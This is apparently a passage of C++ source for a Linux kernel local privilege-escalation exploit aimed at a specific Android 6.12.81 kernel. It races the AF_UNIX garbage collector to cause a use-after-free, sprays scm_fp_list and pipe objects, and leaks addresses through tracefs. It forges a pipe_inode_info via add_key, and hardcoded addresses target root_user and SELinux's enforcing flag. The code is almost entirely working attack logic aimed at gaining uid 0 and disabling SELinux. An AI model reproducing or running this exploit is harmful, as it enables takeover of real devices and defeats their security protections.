#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/timerfd.h>
#include <sys/prctl.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/resource.h>
#include <sys/eventfd.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <sched.h>
#include <time.h>
#include <limits.h>
#include <atomic>
#include <optional>
#include <errno.h>
#include <poll.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <linux/futex.h>
#include <sys/xattr.h>
#include <sys/utsname.h>

#ifndef __NR_finit_module
#define __NR_finit_module 273
#endif

static void unxdbg_reset(void);
static int fd_count_probe(int fd);
static int fd_count_probe(int fd);

/* Flush the redirected log to disk so a kernel panic during the fragile
 * post-exploit handoff does not leave an all-zero file behind. */
static void hes_sync(void)
{
    fflush(stdout);
    (void)fsync(1);
}


#if defined(__aarch64__)
#define CPU_RELAX() asm volatile("yield" ::: "memory")
#else
#define CPU_RELAX() asm volatile("pause" ::: "memory")
#endif

#define NUM_DUMMY          1000 // length of the long cycle of sockets
static void shrink_pipe(int fd);

/* A failed attempt that already ran Step 7 has freed the UAF pipe's
 * pipe_inode_info while its alias fd still references it.  Letting that
 * process exit runs free_pipe_info() a second time (double kfree of
 * pipe->bufs) and, worse, account_pipe_buffers() with a stale/garbage
 * nr_accounted, which underflows the uid's pipe-user-pages counter.
 * A negative counter makes every later pipe() come back with only
 * PIPE_MIN_DEF_BUFFERS slots, so the following attempts can never grow the
 * UAF pipe and the whole chain dies.  Park the failed child with SIGSTOP
 * instead: its fd table (and therefore every reference) stays alive, so no
 * cleanup ever runs.  The parent reaps the stop, records the pid and tries
 * again; the stopped children are harmless once uid 0 is ours. */
static int g_park_on_fail;
struct exploit_ctx;
static void fail_now(exploit_ctx *ctx);
#define KASAN_NUM_DUMMY    600  // shorter cycle for slower KASAN kernels
/* 251, not 253: kmemdup() copies offsetof(struct scm_fp_list, fp[count]) and
 * the 6.1 struct has fp[] at offset 40 (vertices/edges before user).  With
 * count=251 the copy is exactly 2048 bytes -> kmalloc-cg-2k, and the SLUB
 * freelist pointer of that cache sits just past the object (offset 2048), so
 * a freed-but-not-reclaimed list is peeked without the loop ever reading the
 * encoded pointer (253 pipes would allocate 2064 -> kmalloc-cg-4k and copy a
 * pointer the get_file() loop would dereference). */
#define NUM_SCM_PIPES      251
#define SCM_MAX_FD         253

/* Reclaim spray: must allocate the same 2048-byte copy in kmalloc-cg-2k, so
 * 251 fds -- not 252 (offsetof(fp[252]) = 2056 -> kmalloc-cg-4k, the wrong
 * cache; that was why the burst never reclaimed the victim's list). */
#define SCM_FP_LIST_KMALLOC_CG_2048_COUNT 251
#define SCM_FP_LIST_SPRAY_ROUNDS 50

#define NUM_TRIGGER_TIMERS       200
#define NUM_RECV_TIMERS          700
#define TIMER_STEP_NS            4000L
#define MSG_PEEK_CLOSE_DURATION_NS 50000L
#define TIMER_SETUP_LEAD_NS      15000000L
static long g_lead_ns = TIMER_SETUP_LEAD_NS;

// Default open file limit is 1024 which is not enough for this exploit
/* Raise the soft limit to the hard limit: unix_inflight is checked against
 * it on every SCM_RIGHTS send, and the reclaim spray needs far more than
 * 40000 in-flight fds during the freeze.  Clamped in setup_nofile_limit(). */
#define NOFILE_LIMIT           RLIM_INFINITY
// Safety limit to avoid long CI/CD runs if something goes wrong
#define MAX_RACE_ATTEMPTS      10000

// we need to find a delay for the race, nanoseconds
#define GC_DELAY_START              10000
#define GC_DELAY_STEP               5000
#define GC_DELAY_MAX                150000
#define KASAN_GC_DELAY_START        250000
#define KASAN_GC_DELAY_STEP         10000
#define KASAN_GC_DELAY_MAX          350000

#define SCM_FP_DUP_DELAY_START      1000L
#define SCM_FP_DUP_DELAY_MAX        5000L
#define SCM_FP_DUP_DELAY_STEP       100L

#define PIPE_GROW_NUM_BUFFERS  250
#define PIPE_DEFAULT_BUFFERS   16
/* round_pipe_size(250 * PAGE_SIZE) -> 256 slots */
#define PIPE_GROWN_SZ          (256 * PAGE_SIZE)
#define PAGE_SIZE              4096
#define ORDER_2_PAGE_SIZE      (PAGE_SIZE << 2)  // 16 KiB
#define PAGES_IN_MB            256
#define NUM_SPRAY_SOCKETS      5
#define NUM_PIPE_INODE_HOLD    20

#define PIPE_BUF_FLAG_CAN_MERGE 0x10
#define SPRAY_FILL_BYTE        'G'
#define SPRAY_FILL_U32         (0x01010101u * (uint8_t)SPRAY_FILL_BYTE)

#define KWORKER_ENTER_DELAY_NS            15000L
#define KASAN_KWORKER_ENTER_DELAY_START   20000L
#define KASAN_KWORKER_ENTER_DELAY_STEP    5000L
#define KASAN_KWORKER_ENTER_DELAY_MAX     50000L
#define GC_PURGING_TIME                   10000

/* ── Honor HES-W00 / 6.12.81 (g890797) constants ─────────────────── */
#define TR_PATH                  "/sys/kernel/tracing"
#define LINK_ALLOC_PIPE_INFO_CS  0xffffffc0802b7ed0ULL
#define LINK_PIPE_RESIZE_RING_CS 0xffffffc080752df8ULL
#define LINK_PREPARE_CREDS_CS    0xffffffc08012b360ULL
#define LINK_ROOT_USER           0xffffffc0826a2388ULL
#define HES_PAGE_OFFSET          0xffffff8000000000ULL
#define HES_MEMSTART_ADDR        0x80000000ULL
#define HES_VMEMMAP_START        0xfffffffec0000000ULL
#define CS_LOW_MASK              0x1fffffULL
/* Honor HES-W00 (6.12.81 g890797) manager handoff constants.
 * phys_base = rt_text - kimage_voffset = 0xc7800000 was measured identical on
 * two independent boots (slides 0x1589800000 / 0x1fb6200000); text and data
 * share one KASLR slide, so selinux_state's physical address is fixed:
 *   0xc7800000 + (0xffffffc08292ebd0 - 0xffffffc080000000) = 0xca12ebd0.
 * BTF layout: struct selinux_state { bool enforcing@0x0; bool initialized@0x1;
 * bool policycap[9]@0x2; ... }.  Only byte 0 is ever changed. */
#define LINK_TEXT                 0xffffffc080000000ULL
#define LINK_SELINUX_STATE        0xffffffc08292ebd0ULL
#define HES_KERNEL_PHYS_BASE      0xc7800000ULL
#define HES_SELINUX_PHYS          (HES_KERNEL_PHYS_BASE + (LINK_SELINUX_STATE - LINK_TEXT))
#define HES_SELINUX_PFN           (HES_SELINUX_PHYS >> 12)
#define HES_SELINUX_OFF           ((uint32_t)(HES_SELINUX_PHYS & 0xfffULL))
#define HES_KSU_DIR               "/data/local/tmp/winpad-ksu"
#define HES_KERNEL_RELEASE        "6.12.81-android16-6-g890797cbdad4-abogki586174351-4k"
#ifndef __NR_add_key
#define __NR_add_key 217
#endif
#define STEP9_FRESH_MAX_PIPES    128
#define STEP9_MAX_USAGE_MARKER   300u

static uint64_t g_slide;
static uint64_t g_uaf_pipe_addr;
static uint64_t g_uaf_bufs_addr;
static char g_xattr_path[256] = "/data/local/tmp/x53361_l0";
static const char *g_xattr_target = "/data/local/tmp/x53361_target";
static volatile int g_step9_go, g_step9_success, g_step9_done;
static volatile int g_step9_seq;
static int g_step9_alias_fd = -1;
static int g_step9_krw_w = -1;
static int g_step9_helper_cpu = 0;
static int g_step9_parent_cpu = 2;
static long g_step9_delay_ns = 1000;
static int g_step9_iters;
static int g_skip_selinux_patch;

/* Deterministic AF_UNIX GC race (adapted from the clean-room EK-56661
 * harness): trigger the second GC only after the first one started, block in
 * unix_add_edges() until the first GC releases unix_gc_lock, then wait
 * gc_delay and close the receiver inside the second walk. */
static int  g_sync_race;
static int  g_sync_rand;
static int  g_sync_probe;
static long g_sync_kw_ns = 100000L;
static long g_sync_gc_ns = 0L;
static int  g_sync_ntrig = 4;
static long g_sync_peek_ns = 0L;
static long g_sync_stall_off_ns = 3000L;
static long g_sync_prepeek_ns = 0L;
static int  g_sync_timer_us = 0;
static int  g_sync_pstall = 1;
static int  g_no_tfs;
static long g_sync_stall_dur_ns = 2000000L;
static int  g_sync_nround = 100;
static long g_sync_gap_ns = 10000L;
static long g_sync_thresh_ns = 25000L;
static long g_sync_tdelay_ns = 20000L;
static int  g_sync_used_round;
static long g_sync_block_ns;
static volatile int g_sync_round, g_sync_stop;
static int  g_sync_syncsv[2] = { -1, -1 };
static int  g_sync_syncfd = -1;
/* Pre-armed timerfd burst aligned to the big MSG_PEEK. */
static int  g_sync_burst_n = 0;
static long g_sync_burst_at_ns = 700000L;
static long g_sync_burst_off_ns = 10000L;
static long g_sync_burst_recv_lead_ns = 80000L;
static long g_sync_burst_recv_delay_ns = 30000L;
static long g_sync_burst_min_remain_ns = 40000L;
static long g_sync_spray_at_ns = 400000L;
static int  g_stop_after_under;
static int  g_sync_pregc = 1;
static long g_sync_pregc_wait_us = 10000L;
static pthread_barrier_t g_sync_bar;

static int  g_vuln_trigger;
static int  g_num_dummy = NUM_DUMMY;
static long g_kworker_enter_delay_ns = KWORKER_ENTER_DELAY_NS;
static int  g_recv_trigger_gc = 1;  /* recv thread also triggers a GC (6.12 desync) */
static int  g_max_attempts = MAX_RACE_ATTEMPTS;
static int  g_num_trigger_timers = NUM_TRIGGER_TIMERS;
static int  g_num_recv_timers = NUM_RECV_TIMERS;
static long g_peek_close_ns = MSG_PEEK_CLOSE_DURATION_NS;
static long g_timer_step_ns = TIMER_STEP_NS;
static long g_stall_ns;        /* >0: preempt the peek thread mid-loop */
static long g_stall_off_ns = 20000;
static long g_stall_off_step;
static long g_stall_off_max;

/* ── Precise preemption stall ────────────────────────────────────────
 * The scm_fp_dup() get_file() loop is only ~2us long, while the GC frees
 * the victim's scm_fp_list anywhere from immediately to milliseconds
 * after the peek enters.  A hrtimer storm is too coarse to stretch that
 * window (and timer wakeups jitter ~100us in a KVM guest).  Instead a
 * waker thread spins on a CPU that is *not* the recv CPU and futex-wakes
 * a SCHED_OTHER stall thread pinned to the recv CPU, while the recv
 * thread itself is demoted to SCHED_IDLE.  An IPI-delivered wakeup
 * preempts it within a couple of microseconds, and because SCHED_IDLE
 * only runs when nothing else wants the CPU, the recv thread cannot
 * resume until the stall thread exits.  That turns the ~2us loop into a
 * ~millisecond one, so any GC free that happens while the loop is
 * suspended is caught. */
static int  g_pstall;               /* enable precise stall */
static long g_pstall_dur_ns = 2000000L;
static int  g_wake_cpu = 2;
static volatile int g_pstall_armed;
static volatile int g_pstall_word __attribute__((aligned(64)));
static volatile int g_pstall_done;
static long g_pstall_deadline_ns;
static int  g_recv_idle;            /* demote the peek thread's nice */
static int  g_recv_spin;            /* spin (never sleep) up to peek_time so
                                     * the recv CPU is not an "idle" pick for
                                     * the unbound GC worker */
/* Cache thrash on the peek CPU just before the peek.  The 251 file structs
 * behind the victim's fds are normally cache-hot, so scm_fp_dup()'s
 * get_file() loop finishes in ~1.5us -- far too narrow a target for a
 * timerfd burst.  Touching a large buffer immediately before the syscall
 * evicts them, turning the loop into a run of cache misses that lasts tens
 * of microseconds. */
static int  g_permute = 1;
static long g_sweep_mb;
static char *g_sweep_buf;
static volatile long g_sweep_passes;
static int  g_gc_trig2;        /* GC thread queues the second GC (keeps it on CPU0) */
static int  g_recv_nice;
static int  g_no_close;

/* Multi-CPU reclaim storm: one thread per listed CPU, each sending fpls with
 * 251 fds (the victim's exact 2048-byte kmalloc-cg-2k allocation) as fast as
 * it can around the GC free.  The GC kworker runs on an unknown CPU, and
 * SLUB's just-freed object only lands on that CPU's freelist, so a spray on
 * every other CPU is what makes the reclaim happen. */
/* 250 fds: the fpl is 40 + 250*8 = 2040 bytes, still kmalloc-cg-2k
 * (same cache as the victim's 251-fd fpl), but scm_fp_dup()'s count is
 * not 251 so the lab kernel's unx_sleep_ms hook leaves the spray alone. */
#define SPRAY_MAX_FDS 251
/* The GC frees the victim fpl on whatever CPU the unbound work item runs
 * on, and SLUB hands the freed 2k object to the next allocation made on
 * that CPU.  The stall thread is the only thread of ours running on the
 * recv CPU while scm_fp_dup()'s get_file() loop is frozen, so it queues
 * 250-fd scm_fp_lists itself: the message that takes the freed slot leaves
 * a live fpl there, and when the loop resumes it calls get_file() on that
 * fpl's entries.  Those extra references are never dropped, which is what
 * spray_refleak_probe() reports. */
static int  g_stall_send = 1;
static long g_stall_send_gap_ns = 150000;
static int  g_stall_send_max = 80;
static int  g_stall_sv[2] = { -1, -1 };
static int  g_stall_fds[SPRAY_MAX_FDS];
static volatile int g_stall_sent;

static int g_spray_cpus[16];
static int g_spray_ncpus;
static int g_drain_cpus[16];
static int g_drain_ncpus;
static long g_spray_pre_ns  = 200000;
static long g_spray_dur_ns  = 25000000;
/* Pause between reclaim messages.  A tight send loop charges memcg and
 * starves the GC worker (the walk grows to milliseconds, jittering the
 * free); a few tens of microseconds is enough to stay the next allocation
 * after the free while leaving the GC at its natural speed. */
static long g_spray_pause_ns = 50000;
static volatile int g_spray_go;
static volatile int g_spray_stop;
static struct timespec g_spray_t0;

/* Undercount verdict on a stock kernel (UNX_UNDER_EOF).  The reclaim storm
 * sends one pipe's write end 250 times, so every entry of the sprayed fpl
 * points at the same file.  If scm_fp_dup()'s get_file() loop runs on that
 * sprayed fpl, the pipe gains references nobody owns; the fds installed for
 * our pipes never got one.  After the peek the storm is stopped, its socket
 * queues (which hold the ordinary references) and our own write end are
 * closed: a non-blocking read() on the read end that does not report EOF
 * (EAGAIN) means a reference leaked, i.e. the undercount really happened.
 * This makes a missed freeze visible without the lab kernel, so such an
 * attempt can be retried instead of parking a half-corrupted child. */
static int  g_under_eof;
static int  g_under_eof_leaks;
static int  g_under_eof_checked;
static int  g_spray_pipe[16][2];

/* Scheduled single-shot reclaim: each thread sends one 252-fd message per
 * pre-created socketpair at a chosen absolute time around the GC free.  A
 * queued message keeps its scm_fp_list allocated, so the victim's slot stays
 * occupied with count=252 / valid fp[0..251] (a freed one would expose the
 * SLUB freelist pointer at fp[251] and crash the get_file() loop). */
static int  g_sched_spray;
static long g_sched_at_ns   = 600000;
static long g_sched_gap_ns  = 8000;
static int  g_sched_count   = 8;
#define SCHED_SPRAY_MAX 32

struct sched_spray_arg {
    int cpu;
    int count;
    int sv[SCHED_SPRAY_MAX][2];
};

struct spray_arg {
    int cpu;
    int idx;
    int pair;
    int efds[SPRAY_MAX_FDS];
};
/* Senders must not free on their own CPU: a sender that drained its own
 * socket would hand every object straight back to c->freelist and never pull
 * the slab's page freelist again -- which is exactly where SLUB puts the
 * victim's freed fpl.  Dedicated drainer threads on other CPUs keep
 * unix_inflight low so the storm can run for the whole freeze while the
 * senders keep consuming fresh page freelists. */
/* Each sprayer rotates over several socketpairs.  One pair's receive
 * queue fills after a few hundred 250-fd messages, and a blocked sender
 * stops allocating; many pairs keep the sprayer allocating for the whole
 * GC window without needing drainers. */
#define SPRAY_PAIRS 16
static int g_spray_sv[16][SPRAY_PAIRS][2];
static int g_spray_npairs = 16;
struct drain_arg {
    int cpu;
    int idx;
    int stride;
};
/* Peek reclaim storm.  sendmsg() on an AF_UNIX socket allocates the 2K
 * scm_fp_list *before* it takes unix_gc_lock, so during a GC every sender
 * ends up parked in unix_add_edges() and stops allocating -- the lab sends
 * 2-3 messages in a 300 ms window.  MSG_PEEK on a socket whose queue already
 * holds a 251-fd message instead calls scm_fp_dup() with no GC lock at all:
 * each peek allocates a fresh 2K fpl with 251 valid file pointers and frees
 * it again in scm_detach_fds(), which is exactly the object the frozen
 * get_file() loop must find.  One pre-filled socket per CPU. */
static int g_peek_spray_cpus[16];
static int g_peek_spray_ncpus;
static int g_peek_sv[16][2];
static int g_peek_efds[SPRAY_MAX_FDS];
static void start_peek_spray(void);
struct peek_spray_arg {
    int cpu;
    int idx;
};
static int  g_gc_cpu = 0, g_recv_cpu = 1;
static int  g_measure_purge;
static int  g_undercount_probe;
/* Lab knob: a racing 1-byte MSG_PEEK on the same queue can hit the same UAF
 * and oops before the results are printed.  Production keeps it on. */
static int  g_qcheck = 1;
/* Result of the last attempt's MSG_PEEK: how many of the received pipe fds
 * have f_count == 1 while two references exist (a real undercount) and how
 * many pipe fds were received at all.  c1 == 0 means the freeze missed and
 * the chain cannot work, so the attempt can exit before it frees anything. */
static int  g_under_c1, g_under_fifo, g_under_n;
/* The fd_count_probe() backend exists only on the instrumented lab kernel.
 * Without it c1 is always 0 and must not be read as "no undercount". */
static int  g_under_c1_known;

/* Fork-shared out-of-band result of the current attempt.  A child that has
 * to park (SIGSTOP) after Step 7 cannot tell the parent anything through its
 * exit status, yet the parent still needs to know whether the peek was too
 * late or the timer storm missed, so it can move the right knob. */
enum {
    REASON_NONE = 0,
    REASON_UNDER,        /* undercount established: the chain is running */
    REASON_NOT_STALLED,  /* list copied, get_file() loop not frozen */
    REASON_BURST_EARLY,  /* freeze landed before kmemdup() copied the live
                          * list (the aliases are reclaimed spray fds) */
    REASON_TOO_LATE,     /* queue empty or already partially purged */
    REASON_CHAIN_LOST,   /* past Step 7, the chain failed: memory state is
                          * now corrupted (second free of the pipe, page
                          * refcount and pipe accounting damage) */
    REASON_ALIAS_STALE,  /* the freed pipe_inode_info behind the alias was
                          * reused before Step 9; nothing was freed, retry */
};
static volatile int *g_attempt_reason;
/* Step tracer: the child only stores an int into this shared page, and a
 * watcher thread in the parent prints the transitions.  A printf from the
 * child would insert a syscall into the Step 7-9 window and change the
 * very race it is meant to observe. */
static volatile int *g_step_shm;
static int g_trace_cpu = -1;

static inline void step_mark(int n) {
    if (g_step_shm)
        *g_step_shm = n;
}

/* f_count contention widening: a helper thread on another CPU hammers
 * dup()+close() on the very fds stored in the victim fpl.  Every
 * get_file() in scm_fp_dup()'s loop then has to pull the struct file's
 * f_count cacheline away from the helper, turning the ~1.5us loop into a
 * long run of coherence misses (a much wider target for the freeze). */
static int  g_contend, g_contend_cpu = 3;
static long g_contend_ns = 4000000L;
static long g_contend_pre_ns = 300000L;
static volatile int g_contend_go, g_contend_stop;
static volatile long g_contend_ops;
static volatile unsigned long long g_contend_last_ns;
static int  g_contend_fds[256];
static int  g_contend_nfds;
/* Payload bytes carried by the pipes skb and copied by the MSG_PEEK before
 * consume_skb(). 0 keeps the legacy 1-byte message. Widening this copy
 * shifts the consume_skb()+scm_fp_dup() loop later in absolute time so the
 * GC's kfree_skb() purge can land inside the get_file() loop. */
static long g_peek_data;

struct pipe_fds { int read; int write; };

struct exploit_ctx {
    int receiver_fd;
    int victim_fd;
    int peeked_fds[SCM_MAX_FD];
    int peek_count;
    // 251 pipes sent via SCM
    pipe_fds scm_pipes[NUM_SCM_PIPES];

    // scm_fp_list reclamation
    int reclaim_sv[2];
    int reclaim_efds[SCM_FP_LIST_KMALLOC_CG_2048_COUNT];
    long gc_delay;
    long scm_fp_dup_delay;
    long peek_close_ns;

    struct timespec  start_time;
    std::atomic<int> start_time_set{0};

    // KRW via pipe_buffers
    int spray_svs[NUM_SPRAY_SOCKETS][2];
    int spray_sv[2];
    int krw_pipe[2];
    int hold_pipes[NUM_PIPE_INODE_HOLD][2];
    char *spray_page;
    char readback[ORDER_2_PAGE_SIZE];
    uint64_t leaked_page;
    uint64_t leaked_ops;
    uint64_t struct_page_size;
    uint64_t pipe_buffer_size;
    uint64_t pipe_buffer_off_page;
    uint64_t pipe_buffer_off_offset;
    uint64_t pipe_buffer_off_len;
    uint64_t pipe_buffer_off_ops;
    uint64_t pipe_buffer_off_flags;
};


static inline void pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

/* ── Step 9 support: tracefs address leaks + helper process ─────────── */

struct tfs_evt { uint16_t type; int pid; uint64_t cs, ptr, req, alloc; };
#define TFS_MAX_EV 4096
static struct tfs_evt g_tfs_ev[TFS_MAX_EV];
static int g_tfs_nev;

static int tfs_wf(const char *path, const char *s, int append)
{
    int f = open(path, O_WRONLY | (append ? O_APPEND : O_TRUNC));
    if (f < 0) return -1;
    ssize_t n = write(f, s, strlen(s));
    close(f);
    return n == (ssize_t)strlen(s) ? 0 : -1;
}
static void tfs_on(int on) { tfs_wf(TR_PATH "/tracing_on", on ? "1" : "0", 0); }
static void tfs_ev(int on, const char *name)
{
    char b[128];
    snprintf(b, sizeof b, "%senable_event:kmem:%s\n", on ? "" : "!", name);
    tfs_wf(TR_PATH "/events/kmem/rss_stat/trigger", b, 1);
}
static void tfs_clear(void) { tfs_on(0); tfs_wf(TR_PATH "/trace", "0\n", 0); }

static void tfs_parse_page(const unsigned char *page)
{
    uint32_t commit = *(const uint32_t *)(page + 8);
    if (commit > 4080) commit = 4080;
    const unsigned char *p = page + 16;
    uint32_t off = 0;
    while (off + 4 <= commit && g_tfs_nev < TFS_MAX_EV) {
        uint32_t w = *(const uint32_t *)(p + off);
        uint32_t tl = w & 0x1f, td = w >> 5;
        if (tl == 29) {
            if (!td) break;
            uint32_t l = *(const uint32_t *)(p + off + 4) + 4;
            if (!l) break;
            off += l;
            continue;
        }
        if (tl == 30 || tl == 31) { off += 8; continue; }
        uint32_t dlen, evlen, doff;
        if (tl == 0) {
            uint32_t l = *(const uint32_t *)(p + off + 4);
            dlen = l; evlen = l + 4; doff = off + 8;
        } else {
            dlen = tl * 4; evlen = dlen + 4; doff = off + 4;
        }
        if (off + evlen > commit) break;
        const unsigned char *d = p + doff;
        if (dlen == 56) {
            struct tfs_evt e;
            memset(&e, 0, sizeof e);
            e.type = *(const uint16_t *)d;
            e.pid = *(const int *)(d + 4);
            e.cs = *(const uint64_t *)(d + 8);
            e.ptr = *(const uint64_t *)(d + 16);
            e.req = *(const uint64_t *)(d + 24);
            e.alloc = *(const uint64_t *)(d + 32);
            g_tfs_ev[g_tfs_nev++] = e;
        }
        off += evlen;
    }
}
static void tfs_drain(void)
{
    g_tfs_nev = 0;
    for (int cpu = 0; cpu < 8 && g_tfs_nev < TFS_MAX_EV; cpu++) {
        char path[160];
        snprintf(path, sizeof path, TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        int fd = open(path, O_RDONLY | O_NONBLOCK);
        if (fd < 0) continue;
        unsigned char buf[4096];
        for (int i = 0; i < 512 && g_tfs_nev < TFS_MAX_EV; i++) {
            ssize_t r = read(fd, buf, sizeof buf);
            if (r <= 0) break;
            tfs_parse_page(buf);
        }
        close(fd);
    }
}
static void tfs_rss_kick(void)
{
    void *p = mmap(NULL, 8 * PAGE_SIZE, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p != MAP_FAILED) {
        volatile char *c = (volatile char *)p;
        for (int i = 0; i < 8; i++)
            c[i * PAGE_SIZE] = (char)(i + 1);
    }
}
static void tfs_begin(void)
{
    tfs_ev(0, "kmalloc");
    tfs_clear();
    tfs_ev(1, "kmalloc");
    tfs_clear();
    tfs_on(1);
    /* enable_event is a soft trigger: kmalloc stays SOFT_DISABLED until an
     * rss_stat event fires.  Fault fresh anon pages so it is armed before
     * the traced pipe operations. */
    tfs_rss_kick();
}
static void tfs_end(void)
{
    tfs_on(0);
    tfs_ev(0, "kmalloc");
    tfs_drain();
}
static void tfs_begin_event(const char *name)
{
    tfs_ev(0, "kmalloc");
    tfs_ev(0, "kmem_cache_alloc");
    tfs_clear();
    tfs_ev(1, name);
    tfs_clear();
    tfs_on(1);
}
static void tfs_end_event(const char *name)
{
    tfs_on(0);
    tfs_ev(0, name);
    tfs_drain();
}

struct step9_shm {
    volatile int gen;
    volatile int prep_done;
    volatile int prep_ok;
    volatile int arm;
    volatile int go;
    volatile int started;
    volatile int done;
    volatile int rc;
    volatile int err;
    volatile long t0;
    volatile long t1;
    volatile uint64_t pipe_addr;
    volatile uint64_t bufs_addr;
    volatile uint64_t root_user;
};
static struct step9_shm *g_s9;
static pid_t g_s9_helper_pid;
static int g_slide_ok;

static long s9_now_ns(void)
{
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (long)t.tv_sec * 1000000000L + t.tv_nsec;
}

static int page_is_resident(void *addr)
{
    unsigned char vec[2] = { 0, 0 };
    uintptr_t a = (uintptr_t)addr & ~(uintptr_t)0xfff;
    if (mincore((void *)a, 4096, vec) != 0)
        return -1;
    return vec[0] & 1;
}

/* Runs in a forked child (own files_struct, single task).  It prepares a
 * two-page payload whose first page holds a fake pipe_inode_info at offset
 * 3912 and whose second page is evicted from the page cache, so add_key()'s
 * copy_from_user() stalls on the last 8 bytes right after the 184-byte struct
 * has been copied into the freed kmalloc-192 object. */
static void step9_helper_main(struct step9_shm *s)
{
    pid_t parent = getppid();
    pin_cpu(g_step9_helper_cpu);

    char pa[160], pb[160];
    snprintf(pa, sizeof pa, "/data/local/tmp/p53361_p9a_%d.bin", (int)parent);
    snprintf(pb, sizeof pb, "/data/local/tmp/p53361_p9b_%d.bin", (int)parent);
    int fda = open(pa, O_RDWR | O_CREAT | O_TRUNC, 0666);
    int fdb = open(pb, O_RDWR | O_CREAT | O_TRUNC, 0666);
    if (fda < 0 || fdb < 0) _exit(2);
    unsigned char *tmp = (unsigned char *)calloc(1, 4096);
    if (!tmp) _exit(2);
    if (write(fda, tmp, 4096) != 4096 || write(fdb, tmp, 4096) != 4096) _exit(2);
    fsync(fda);
    fsync(fdb);
    unsigned char *map = (unsigned char *)mmap(NULL, 8192, PROT_NONE,
                                               MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (map == MAP_FAILED) _exit(2);
    if (mmap(map, 4096, PROT_READ, MAP_SHARED | MAP_FIXED, fda, 0) == MAP_FAILED) _exit(2);
    if (mmap(map + 4096, 4096, PROT_READ, MAP_SHARED | MAP_FIXED, fdb, 0) == MAP_FAILED) _exit(2);
    (void)*(volatile unsigned char *)(map + 3912);

    long t_start = s9_now_ns();
    int prepared_gen = 0;
    for (;;) {
        if (getppid() != parent) _exit(0);
        int gen = __atomic_load_n(&s->gen, __ATOMIC_ACQUIRE);
        if (gen != 0 && gen != prepared_gen) {
            unsigned char *f = tmp + 3912;
            uint64_t pipe = s->pipe_addr;
            memset(tmp, 0, 4096);
            *(uint64_t *)(f + 0x38) = pipe + 0x38;   /* rd_wait.head.next */
            *(uint64_t *)(f + 0x40) = pipe + 0x38;   /* rd_wait.head.prev */
            *(uint64_t *)(f + 0x50) = pipe + 0x50;   /* wr_wait.head.next */
            *(uint64_t *)(f + 0x58) = pipe + 0x50;   /* wr_wait.head.prev */
            *(uint32_t *)(f + 0x60) = 0;             /* head */
            *(uint32_t *)(f + 0x64) = 0;             /* tail */
            *(uint32_t *)(f + 0x68) = STEP9_MAX_USAGE_MARKER;
            *(uint32_t *)(f + 0x6c) = 256;           /* ring_size */
            *(uint32_t *)(f + 0x70) = 256;           /* nr_accounted */
            *(uint32_t *)(f + 0x7c) = 2;             /* files */
            *(uint32_t *)(f + 0x80) = 1;             /* r_counter */
            *(uint32_t *)(f + 0x84) = 1;             /* w_counter */
            *(uint64_t *)(f + 0xa8) = s->bufs_addr;  /* bufs */
            *(uint64_t *)(f + 0xb0) = s->root_user;  /* user */
            if (pwrite(fda, tmp, 4096, 0) != 4096) _exit(3);
            fsync(fda);
            (void)*(volatile unsigned char *)(map + 3912);
            int ok = 0;
            for (int tries = 0; tries < 5; tries++) {
                madvise(map + 4096, 4096, MADV_DONTNEED);
                posix_fadvise(fdb, 0, 4096, POSIX_FADV_DONTNEED);
                if (page_is_resident(map + 4096) == 0) { ok = 1; break; }
                usleep(1000);
            }
            s->prep_ok = ok;
            prepared_gen = gen;
            __atomic_store_n(&s->prep_done, gen, __ATOMIC_RELEASE);
        }
        if (__atomic_load_n(&s->arm, __ATOMIC_ACQUIRE)) break;
        if (s9_now_ns() - t_start > 4000000000L) _exit(0);
        usleep(50);
    }

    /* Spin (yielding while main is still on this CPU) until main has freed
     * the fresh pipe and moved away. */
    for (;;) {
        if (__atomic_load_n(&s->go, __ATOMIC_ACQUIRE)) break;
        if (getppid() != parent) _exit(0);
        if (s9_now_ns() - t_start > 4000000000L) _exit(0);
        CPU_RELAX();
        sched_yield();
    }

    __atomic_store_n(&s->started, 1, __ATOMIC_RELEASE);
    s->t0 = s9_now_ns();
    errno = 0;
    long rc = syscall(__NR_add_key, "user", "cve53361p9", map + 3912, 192, -1);
    s->err = errno;
    s->t1 = s9_now_ns();
    s->rc = (int)rc;
    __atomic_store_n(&s->done, 1, __ATOMIC_RELEASE);
    unlink(pa);
    unlink(pb);
    _exit(0);
}

static void step9_helper_spawn(void)
{
    if (g_s9) return;
    struct step9_shm *s = (struct step9_shm *)mmap(NULL, 4096,
            PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (s == MAP_FAILED) return;
    memset(s, 0, sizeof(*s));
    pid_t pid = fork();
    if (pid < 0) return;
    if (pid == 0) {
        step9_helper_main(s);
        _exit(0);
    }
    g_s9 = s;
    g_s9_helper_pid = pid;
}

static void step9_publish_prep(void)
{
    if (!g_s9) return;
    g_s9->pipe_addr = g_uaf_pipe_addr;
    g_s9->bufs_addr = g_uaf_bufs_addr;
    g_s9->root_user = LINK_ROOT_USER + g_slide;
    int g = g_s9->gen + 1;
    __atomic_store_n(&g_s9->gen, g, __ATOMIC_RELEASE);
}

static int step9_ready_mask(void)
{
    return g_s9 && g_uaf_pipe_addr && g_uaf_bufs_addr && g_slide_ok;
}

static int step9_prep_sync(void)
{
    if (!step9_ready_mask()) return -1;
    int gen = __atomic_load_n(&g_s9->gen, __ATOMIC_ACQUIRE);
    if (gen == 0) return -1;
    long t0 = s9_now_ns();
    while (__atomic_load_n(&g_s9->prep_done, __ATOMIC_ACQUIRE) != gen) {
        if (s9_now_ns() - t0 > 4000000000L) return -1;
        usleep(20);
    }
    return __atomic_load_n(&g_s9->prep_ok, __ATOMIC_ACQUIRE) ? 0 : -1;
}

static void step9_arm_helper(void)
{
    if (g_s9) __atomic_store_n(&g_s9->arm, 1, __ATOMIC_RELEASE);
}

